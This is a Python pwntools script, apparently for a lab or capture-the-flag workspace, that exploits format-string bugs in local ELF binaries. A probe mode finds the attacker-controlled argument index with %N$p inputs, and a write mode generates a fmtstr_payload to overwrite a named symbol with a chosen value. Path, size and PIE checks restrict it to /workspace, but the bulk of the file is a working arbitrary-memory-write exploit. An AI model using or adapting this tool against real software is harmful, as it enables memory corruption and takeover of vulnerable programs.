#!/usr/bin/env python3
"""Bounded local format-string probing and write verification."""

import argparse
import json
import os
import re
import sys

from pwn import ELF, context, fmtstr_payload, p32, process

MARKER = b"QWERTY12"


def fail(message: str, code: int = 2) -> None:
    print(json.dumps({"error": message}), file=sys.stderr)
    raise SystemExit(code)


def safe_binary(value: str) -> str:
    workspace = "/workspace"
    lexical = os.path.abspath(value)
    if os.path.commonpath((workspace, lexical)) != workspace:
        fail("binary path escaped /workspace")
    current = workspace
    for component in os.path.relpath(lexical, workspace).split(os.sep):
        current = os.path.join(current, component)
        if os.path.islink(current):
            fail("symbolic links are forbidden in binary paths")
    resolved = os.path.realpath(lexical)
    if not os.path.isfile(resolved):
        fail("binary must be a regular non-symlink file")
    return resolved


def run_probe(binary: str, maximum: int) -> None:
    expected = int.from_bytes(MARKER, "little")
    found = None
    for index in range(1, maximum + 1):
        io = process(binary)
        io.sendline(MARKER + f"|%{index}$p|".encode())
        output = io.recvall(timeout=2)[:65536]
        match = re.search(rb"\|(0x[0-9a-fA-F]+)\|", output)
        if match and int(match.group(1), 16) == expected:
            found = index
            break
    print(json.dumps({"operation": "probe", "controlled": found is not None, "argument_index": found, "probes": index, "marker_hex": MARKER.hex()}, sort_keys=True))


def run_write(binary: str, offset: int, symbol: str, value: int, marker: str) -> None:
    context.log_level = "error"
    elf = ELF(binary, checksec=False)
    context.binary = elf
    if elf.pie:
        fail("format write requires a non-PIE ELF or a separately verified base")
    if symbol not in elf.symbols:
        fail("target symbol is absent")
    address = int(elf.symbols[symbol])
    # A byte string fixes the write width at exactly four bytes. Passing an integer on
    # amd64 may select an eight-byte %lln and overwrite an adjacent object.
    payload = fmtstr_payload(offset, {address: p32(value)}, write_size="short")
    if len(payload) > 4096:
        fail("generated payload exceeds 4096 bytes")
    io = process(binary)
    io.sendline(payload)
    output = io.recvall(timeout=3)[:65536]
    success = marker.encode() in output
    print(json.dumps({"operation": "write", "target_symbol": symbol, "target_address": address, "target_value": value, "argument_index": offset, "payload_size": len(payload), "success": success, "success_marker": marker}, sort_keys=True))
    if not success:
        print(json.dumps({"output_tail_hex": output[-512:].hex()}), file=sys.stderr)
        raise SystemExit(1)


parser = argparse.ArgumentParser()
subparsers = parser.add_subparsers(dest="operation", required=True)
probe = subparsers.add_parser("probe")
probe.add_argument("binary")
probe.add_argument("--max-index", type=int, default=32)
write = subparsers.add_parser("write")
write.add_argument("binary")
write.add_argument("--offset", type=int, required=True)
write.add_argument("--symbol", required=True)
write.add_argument("--value", type=int, required=True)
write.add_argument("--success-marker", required=True)
args = parser.parse_args()
path = safe_binary(args.binary)
context.log_level = "error"
if args.operation == "probe":
    if not 1 <= args.max_index <= 32:
        fail("max index must be between 1 and 32")
    run_probe(path, args.max_index)
else:
    if not 1 <= args.offset <= 32 or not 0 <= args.value <= 0xFFFFFFFF:
        fail("write arguments are outside bounded limits")
    if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,127}", args.symbol):
        fail("invalid target symbol")
    if not 1 <= len(args.success_marker) <= 128 or any(ord(c) < 32 for c in args.success_marker):
        fail("invalid success marker")
    run_write(path, args.offset, args.symbol, args.value, args.success_marker)
